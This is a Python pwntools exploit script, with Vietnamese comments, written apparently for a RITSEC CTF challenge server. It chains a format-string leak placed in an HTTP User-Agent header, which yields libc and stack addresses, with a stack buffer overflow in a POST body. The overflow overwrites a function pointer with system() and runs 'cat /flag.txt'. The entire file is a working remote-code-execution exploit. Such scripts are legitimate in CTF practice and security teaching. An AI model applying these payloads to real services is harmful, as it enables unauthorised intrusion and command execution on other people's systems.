from pwn import *

HOST = 'careening.ctf.ritsec.club'
PORT = 1501
# context.log_level = 'debug'

libc = ELF('./libc.so.6', checksec=False)
ATOLL_OFF  = libc.sym['atoll']   # 0x46690
SYSTEM_OFF = libc.sym['system']  # 0x58750

# ─── Request 1: Leak libc base ────────────────────────────────────
def leak():
    req = (b"GET /msg/0 HTTP/1.1\r\n"
           b"Host: localhost\r\n"
           b"X-Debug: 1\r\n"
           b"User-Agent: %1$p-%4$p-%6$p\r\n\r\n")
    s = remote(HOST, PORT)
    s.send(req)
    resp = s.recv(4096)
    s.close()
    # Parse 'X-Debug-Info: 0xADDR1-0xADDR2-...\r\n'
    for line in resp.split(b'\r\n'):
        if b'X-Debug-Info' in line:
            vals = line.split(b': ', 1)[1].split(b'-')
            libc_atoll  = int(vals[0], 16)
            param2_val  = int(vals[1], 16)   # stack/heap pointer
            extra_stack = int(vals[2], 16)   # probe các giá trị stack
            return libc_atoll, param2_val, extra_stack

libc_atoll, param2, stack_ptr = leak()
libc_base  = libc_atoll - ATOLL_OFF
system_ptr = libc_base + SYSTEM_OFF
log.success(f"libc base = {hex(libc_base)}")
log.success(f"system() = {hex(system_ptr)}")

# Cần biết địa chỉ stack của cmd string
# → Dùng %5$p/%6$p/... để probe, hoặc dùng one_gadget không cần arg

# ─── Request 2: Overflow → ghi đè function pointer ────────────────
# Đặt cmd string ở đầu POST body (nằm trong local_2838 trên stack)
# Sau đó memcpy copy nó vào local_2b58, ghi đè lên local_2948/2940
CMD = b"cat /flag.txt\x00"
# Giả sử đã có stack_addr của CMD từ bước leak
# cmd_addr ≈ địa chỉ local_2838 trên stack + offset_trong_request

OFFSET_FUNC_PTR = 0x2b58 - 0x2948  # = 528
OFFSET_ARG_PTR  = 0x2b58 - 0x2940  # = 536

# Tính cmd_addr từ stack leak
KNOWN_DELTA = -72
cmd_addr = stack_ptr + KNOWN_DELTA

payload  = CMD
payload += b'A' * (OFFSET_FUNC_PTR - len(CMD))  # padding đến func ptr
payload += p64(system_ptr)   # ghi đè local_2948 = system()
payload += p64(cmd_addr)     # ghi đè local_2940 = &"cat /flag.txt"

body_len = len(payload)
req2 = (f"POST /msg/0 HTTP/1.1\r\n"
        f"Host: localhost\r\n"
        f"Content-Length: {body_len}\r\n"
        f"\r\n").encode() + payload

log.info(f"[!] Leaked Stack Pointer: {hex(stack_ptr)}")

s = remote(HOST, PORT)
s.send(req2)
resp = s.recv(4096)
s.close()
print(resp.decode(errors='replace'))